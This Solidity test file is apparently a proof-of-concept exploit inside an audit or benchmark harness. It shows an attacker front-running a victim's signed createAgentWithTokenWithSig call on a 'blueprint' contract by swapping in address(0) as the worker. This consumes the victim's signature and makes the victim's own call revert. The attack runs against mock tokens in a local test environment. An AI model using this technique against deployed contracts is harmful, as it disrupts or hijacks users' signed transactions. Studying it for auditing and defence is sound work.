// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_225_L03_r1 is ExhibitHarness {
    uint256 constant VICTIM_PK = 0xA11CE;
    uint256 constant USER2_PK = 0xB0B;
    string constant PROPOSAL = "base64Proposal";
    string constant SERVER_URL = "https://app.crestal.network";

    function _fundAndApprove(address user) private {
        mockToken.mint(user, 1000e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _sign(uint256 pk, bytes32 pid) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, PROPOSAL, SERVER_URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        address victim = vm.addr(VICTIM_PK);
        address attacker = vm.addr(0xA77AC);
        address user2 = vm.addr(USER2_PK);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        _fundAndApprove(victim);
        _fundAndApprove(user2);

        bytes32 pid2 = keccak256("user2Project");
        bytes32 pidVictim = keccak256("victimProject");
        bytes memory sig2 = _sign(USER2_PK, pid2);
        bytes memory sigVictim = _sign(VICTIM_PK, pidVictim);

        bytes memory dataBefore = abi.encodeWithSelector(
            blueprint.createAgentWithTokenWithSig.selector,
            pid2, PROPOSAL, workerAddress, SERVER_URL, address(mockToken), sig2
        );
        vm.prank(user2);
        bool okBefore = _probe("createAgentWithTokenWithSig", address(blueprint), dataBefore);
        assertTrue(okBefore, "legitimate before probe failed");

        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(
            pidVictim, PROPOSAL, address(0), SERVER_URL, address(mockToken), sigVictim
        );
        assertTrue(
            blueprint.getLatestDeploymentRequestID(victim) != bytes32(0),
            "attacker substitution did not consume victim signature"
        );

        bytes memory dataAfter = abi.encodeWithSelector(
            blueprint.createAgentWithTokenWithSig.selector,
            pidVictim, PROPOSAL, workerAddress, SERVER_URL, address(mockToken), sigVictim
        );
        vm.prank(victim);
        bool okAfter = _probe("createAgentWithTokenWithSig", address(blueprint), dataAfter);
        assertFalse(okAfter, "victim intended call should revert after substitution");
    }
}
